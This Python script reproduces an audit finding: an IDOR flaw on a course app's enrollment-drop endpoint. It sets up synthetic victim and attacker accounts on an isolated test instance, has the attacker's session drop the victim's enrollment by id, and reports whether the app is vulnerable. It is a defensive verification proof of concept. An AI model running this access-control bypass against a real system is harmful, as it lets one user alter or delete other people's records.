"""Reproduction of FIND-001 (IDOR on POST /enrollments/<id>/drop).

Runs against an isolated in-memory test instance with SYNTHETIC users only.
Usage:  python scripts/repro_find001.py
"""
import os
import sys
import tempfile

sys.path.insert(0, os.path.dirname(os.path.dirname(os.path.abspath(__file__))))
os.environ["APP_ENV"] = "testing"

from app import create_app  # noqa: E402
from app.db import create_user, get_db, init_db  # noqa: E402

tmp = tempfile.mkdtemp()
app = create_app({"TESTING": True, "DATABASE": os.path.join(tmp, "repro.sqlite3"), "SESSION_COOKIE_SECURE": False})
with app.app_context():
    init_db()
    create_user("victim", "Victim Student", "Victim-Synthetic-Pass-1", "student", must_change=False)
    create_user("attacker", "Attacker Student", "Attacker-Synthetic-Pass-1", "student", must_change=False)
    t = create_user("teacher", "Some Teacher", "Teacher-Synthetic-Pass-1", "teacher", must_change=False)
    get_db().execute("INSERT INTO courses (code,title,teacher_id,capacity,created_at) VALUES "
                     "('SSD101','Secure Software Development',?,30,'2026-01-01')", (t,))
    get_db().commit()


def session_client(user, pw):
    c = app.test_client()
    with c.session_transaction() as s:
        s["csrf"] = "tok"
    c.post("/login", data={"username": user, "password": pw, "csrf_token": "tok"})
    with c.session_transaction() as s:
        tok = s["csrf"]
    return c, tok


victim, vt = session_client("victim", "Victim-Synthetic-Pass-1")
victim.post("/courses/1/enroll", data={"csrf_token": vt})
with app.app_context():
    eid = get_db().execute("SELECT id FROM enrollments").fetchone()[0]
print(f"[1] victim enrolled, enrollment id = {eid}")

attacker, at = session_client("attacker", "Attacker-Synthetic-Pass-1")
r = attacker.post(f"/enrollments/{eid}/drop", data={"csrf_token": at})
print(f"[2] attacker POST /enrollments/{eid}/drop -> HTTP {r.status_code}")
with app.app_context():
    left = get_db().execute("SELECT COUNT(*) FROM enrollments WHERE id = ?", (eid,)).fetchone()[0]
print(f"[3] victim enrollment still exists: {bool(left)}")
print("RESULT:", "VULNERABLE (IDOR)" if not left else "NOT VULNERABLE (access denied)")
